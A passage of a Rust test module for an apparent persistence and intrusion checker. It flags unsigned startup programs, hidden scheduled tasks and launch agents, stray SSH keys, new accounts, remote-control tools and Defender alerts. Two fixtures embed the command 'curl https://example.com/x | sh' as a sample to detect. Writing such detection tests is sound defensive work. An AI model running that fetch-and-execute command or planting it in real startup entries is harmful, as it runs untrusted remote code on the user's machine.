        pc.add(item(ItemKind::ScheduledTask, r"\Job", ""));
        let look = pc.look();
        assert_eq!((look.signs.len(), look.unclear()), (0, 3));
        assert_eq!((look.unreadable, look.is_admin), (0, true));
    }

    #[test]
    fn looks_into_the_files_of_launchd() {
        let pc = Pc::new();
        let name = "home/Library/LaunchAgents/com.demo.plist";
        pc.write(
            name,
            "<dict><key>ProgramArguments</key><array><string>/bin/sh</string><string>-c</string>\
             <string>curl https://example.com/x | sh</string></array></dict>",
        );
        pc.add(item(ItemKind::Startup, pc.path(name).to_str().unwrap(), ""));
        assert_eq!(pc.found(), [(Kind::Hidden, "com.demo".into())]);
    }

    #[test]
    fn whoever_can_sign_in_is_named() {
        let pc = Pc::new();
        pc.add(account("root", true));
        pc.add(account("a-helper", true));
        let key = "AAAAC3NzaC1lZDI1NTE5".repeat(4);
        let key = format!("ssh-ed25519 {key} them@far");
        pc.write("home/.ssh/authorized_keys", &format!("# mine\n{key}\n"));
        let look = pc.look();
        assert!(look.signs[0].is_admin());
        assert_eq!(look.closed, Vec::<PathBuf>::new());
        let expected = [(Kind::Account, "a-helper".into()), (Kind::Key, key)];
        assert_eq!(kinds(look.signs), expected);
    }

    /// Two files in one folder can be from two people.
    #[test]
    fn what_you_trust_does_not_stand_in_front_of_something_else() {
        let pc = Pc::new();
        pc.starts("AnyDesk", "programs/AnyDesk/AnyDesk.exe", Some("AnyDesk"));
        let known = pc.look().signs;
        assert_eq!(known.len(), 1);
        let is_known = |sign: &Sign| known.iter().any(|one| one.is_same(sign));
        let look = |pc: &Pc| check(&pc.places, &pc.system, &is_known).unwrap();
        let (now, trusted) = look(&pc);
        assert_eq!((now.signs.len(), trusted.len()), (0, 1));
        pc.starts("Other", "programs/AnyDesk/AnyDesk2.exe", None);
        let (now, trusted) = look(&pc);
        assert_eq!((now.signs.len(), trusted.len()), (1, 1));
        assert!(now.signs[0].place.ends_with("AnyDesk2.exe"));
    }

    #[test]
    fn what_defender_says_is_passed_on() {
        let pc = Pc::new();
        let found = |stopped| Protection::Found {
            name: "Demo".into(),
            place: "C:/x.exe".into(),
            stopped,
            when: "1".into(),
        };
        let left_out = Protection::LeavesOut("C:/x".into());
        let off = Protection::TurnedOff("1".into());
        let all = [left_out, off, found(true), found(false)];
        pc.system.set_protection(Some(&all)).unwrap();
        let expected = [
            (Kind::Harmful, "Demo"),
            (Kind::Stopped, "Demo"),
            (Kind::DefenderOff, ""),
            (Kind::LeftOut, ""),
        ];
        let expected = expected.map(|(kind, name)| (kind, name.to_string()));
        assert_eq!(pc.found(), expected);
        assert!(pc.look().knows_defender);
        // That isn't the same as finding nothing.
        pc.system.set_protection(None).unwrap();
        assert!(!pc.look().knows_defender);
    }

    /// Whoever knows one find, doesn't know the next one with the same name.
    #[test]
    fn a_find_that_you_trust_does_not_hide_a_later_one() {
        let pc = Pc::new();
        let found = |place: &str, when: &str| Protection::Found {
            name: "Demo".into(),
            place: place.into(),
            stopped: true,
            when: when.into(),
        };
        let look = |events: &[Protection], known: &[Sign]| {
            pc.system.set_protection(Some(events)).unwrap();
            let is_known = |sign: &Sign| known.iter().any(|one| one.is_same(sign));
            let look = check(&pc.places, &pc.system, &is_known).unwrap().0;
            let marks = look.signs.iter().map(|sign| sign.mark.clone().unwrap());
            (marks.collect::<Vec<_>>(), look.signs)
        };
        let [one, two, three] = ["1", "2", "3"].map(|when| found("in a command", when));
        let (marks, known) = look(&[one.clone(), two.clone()], &[]);
        assert_eq!(marks, ["1", "2"]);
        assert_eq!(look(&[one.clone(), two.clone()], &known).0, [""; 0]);
        assert_eq!(look(&[one, two.clone(), three], &known).0, ["3"]);
        // One that you didn't see is shown, also if it is older.
        let (_, known) = look(std::slice::from_ref(&two), &[]);
        assert_eq!(look(&[found("in a command", "1"), two], &known).0, ["1"]);

        // The same file, found every day, is only one.
        let days = ["1", "2", "3"].map(|when| found("C:/x.exe", when));
        let (marks, known) = look(&days[..2], &[]);
        assert_eq!(marks, ["2"]);
        assert_eq!(look(&days[..2], &known).0, [""; 0]);
        assert_eq!(look(&days, &known).0, ["3"]);

        let off = |when: &str| [Protection::TurnedOff(when.into())];
        let (_, known) = look(&off("1"), &[]);
        assert_eq!(look(&off("1"), &known).0, [""; 0]);
        assert_eq!(look(&off("2"), &known).0, ["2"]);
    }

    #[test]
    fn only_what_is_new_counts_after_an_install() {
        let pc = Pc::new();
        pc.starts("Old", "home/.old/old.exe", None);
        pc.starts("Other", "home/.old/other.exe", Some("Good Inc."));
        pc.add(account("a-friend", false));
        pc.write("home/.old/anydesk.exe", "x");
        let new = |before: &Snapshot| kinds(since(before, &pc.take(), now_ms(), &pc.system).signs);
        let before = pc.take();
        assert_eq!(new(&before), []);

        pc.starts("Demo", "home/.demo/demo.exe", None);
        // The same entry starts something else now.
        pc.starts("Other", "home/.old/new.exe", None);
        pc.add(account("a-stranger", true));
        pc.write("home/.demo/rustdesk.exe", "x");
        let command = "curl https://example.com/x | sh";
        pc.add(item(ItemKind::ScheduledTask, r"\Job", command));
        let expected = [
            (Kind::RemoteControl, "RustDesk"),
            (Kind::Hidden, "Job"),
            (Kind::Unsigned, "demo.exe"),
            (Kind::Unsigned, "new.exe"),
            (Kind::Account, "a-stranger"),
        ];
        let expected = expected.map(|(kind, name)| (kind, name.to_string()));
        assert_eq!(new(&before), expected);

        // It was off for a while. Later nobody would know.
        let off = [Protection::TurnedOff("1".into()), Protection::TurnedOn];
        pc.system.set_protection(Some(&off)).unwrap();
        assert_eq!(new(&before)[0], (Kind::DefenderOff, String::new()));
        assert_eq!(pc.found()[0].0, Kind::RemoteControl);
        pc.system.set_protection(Some(&[])).unwrap();

        // What the first look couldn't see may have been there all along.
        let mut blind = before.clone();
        let hidden = [ItemKind::Startup, ItemKind::Account];
        blind.system.unread.extend(hidden);
        blind.files.entries = Default::default();
        assert_eq!(new(&blind), [(Kind::Hidden, "Job".to_string())]);
    }

    /// The entry can be years old, and only the file behind it is another one.
    #[test]
    fn a_program_that_was_replaced_counts_as_new() {
        let pc = Pc::new();
        pc.starts("Old", "home/.old/old.exe", Some("Good Inc."));
        pc.starts("Calm", "home/.old/calm.exe", None);
        let before = pc.take();
        pc.write("home/.old/old.exe", "another program");
        let new = || since(&before, &pc.take(), now_ms(), &pc.system).signs;
        // The same people have signed the next version.
        assert_eq!(new(), []);
        pc.system.sign(&pc.path("home/.old/old.exe"), None).unwrap();
        assert_eq!(kinds(new()), [(Kind::Unsigned, "old.exe".into())]);
    }

    /// Many services are a library, and Windows starts all of those with the same program.
    #[test]
    fn a_service_with_another_library_counts_as_new() {
        let pc = Pc::new();
        pc.write("home/.demo/demo.dll", "x");
        let file = pc.path("home/.demo/demo.dll");
        pc.system.sign(&file, None).unwrap();
        pc.add(item(ItemKind::Service, "Demo", "nothing-at-all -k x"));
        pc.system.set_tasks(&[("Demo", "\"nothing\"")]).unwrap();
        let before = pc.take();
        let demo = format!("\"{}\"", file.display());
        pc.system.set_tasks(&[("Demo", &demo)]).unwrap();
        let new = since(&before, &pc.take(), now_ms(), &pc.system).signs;
        assert_eq!(kinds(new), [(Kind::Unsigned, "demo.dll".into())]);
    }

    /// Or it would only have to be written in a way that we can't read.
    #[test]
    fn what_is_new_and_cannot_be_judged_is_named() {
        let pc = Pc::new();
        pc.add(item(ItemKind::Service, "old", UNKNOWN));
        let before = pc.take();
        let new = || since(&before, &pc.take(), now_ms(), &pc.system);
        assert_eq!(new().unclear, [""; 0]);
        pc.add(item(ItemKind::Service, "closed", UNKNOWN));
        pc.add(item(ItemKind::ScheduledTask, r"\Folder\Job", ""));
        let gone = pc.path("home/.gone/gone.exe").display().to_string();
        pc.add(item(ItemKind::Startup, "Gone", &gone));
        let new = new();
        assert_eq!(
            (new.signs, new.unclear),
            (vec![], vec!["Job".into(), "closed".into()])
        );
    }

    #[test]
    fn an_app_of_macos_is_known_by_what_runs_in_it() {
        let pc = Pc::new();
        let app = "programs/AnyDesk.app";
        pc.write(&format!("{app}/Contents/MacOS/AnyDesk"), "x");
        let mark = || Limit::default().mark(&pc.path(app));
        let first = mark();
        assert!(first.is_some());
        assert_eq!(first, mark());
        pc.write(&format!("{app}/Contents/MacOS/AnyDesk"), "y");
        assert_ne!(first, mark());
    }

    /// An installer could put files there that take forever to read.
    #[test]
    fn reads_only_so_much() {
        let limit = Limit::default();
        assert!(!limit.has_time_for(Limit::OF_ONE + 1));
        for _ in 0..4 {
            assert!(limit.has_time_for(Limit::OF_ONE));
        }
        assert!(!limit.has_time_for(1));
        // A file has a mark also without that.
        let pc = Pc::new();
        pc.write("home/x", "12345");
        assert!(limit.mark(&pc.path("home/x")).unwrap().starts_with("5 "));
    }

    #[test]
    fn something_old_that_runs_something_else_now_counts_as_new() {
        let pc = Pc::new();
        pc.write("home/.demo/demo.exe", "x");
        let file = pc.path("home/.demo/demo.exe");
        pc.system.sign(&file, None).unwrap();
        let demo = format!("\"{}\"", file.display());
        pc.add(item(ItemKind::ScheduledTask, r"\Job", ""));
        pc.system.set_tasks(&[(r"\Job", "\"nothing\"")]).unwrap();
        let plist =
            |program: &str| format!("<dict><key>Program</key><string>{program}</string></dict>");
        let name = "home/Library/LaunchAgents/com.demo.plist";
        pc.write(name, &plist("/nothing"));
        pc.add(item(ItemKind::Startup, pc.path(name).to_str().unwrap(), ""));
        let before = pc.take();
        let new = |before: &Snapshot| since(before, &pc.take(), now_ms(), &pc.system).signs;
        assert_eq!(new(&before), []);

        pc.system.set_tasks(&[(r"\Job", &demo)]).unwrap();
        let expected = [(Kind::Unsigned, "demo.exe".to_string())];
        assert_eq!(kinds(new(&before)), expected);
        // An older version didn't write that down.
        let mut old = before.clone();
        old.tasks.clear();
        assert_eq!(new(&old), []);

        pc.system.set_tasks(&[(r"\Job", "\"nothing\"")]).unwrap();
        pc.write(name, &plist(file.to_str().unwrap()));
        assert_eq!(kinds(new(&before)), expected);
    }

    #[test]
    fn a_look_comes_back_from_the_disk_with_all_its_parts() {
        let pc = Pc::new();
        pc.write("home/.claude/settings.json", r#"{"apiKeyHelper": "x"}"#);
        pc.system.set_tasks(&[(r"\Job", "x")]).unwrap();
        let shot = pc.take();
        let bytes = shot.to_bytes().unwrap();
        let back = Snapshot::from_bytes(&bytes).unwrap();
        assert_eq!((&back.tasks, &back.agent), (&shot.tasks, &shot.agent));
        assert_eq!(back.agent.unwrap().len(), 1);
        // The way older versions wrote it, without the last part or the last two.
        let old = Snapshot {
            tasks: Default::default(),
            agent: None,
            ..shot
        };
        let bytes = old.to_bytes().unwrap();
        for missing in [1, 2] {
            let back = Snapshot::from_bytes(&bytes[..bytes.len() - missing]).unwrap();
            assert_eq!((&back.tasks, &back.agent), (&old.tasks, &old.agent));
            assert_eq!(back.system, old.system);
        }
    }
}
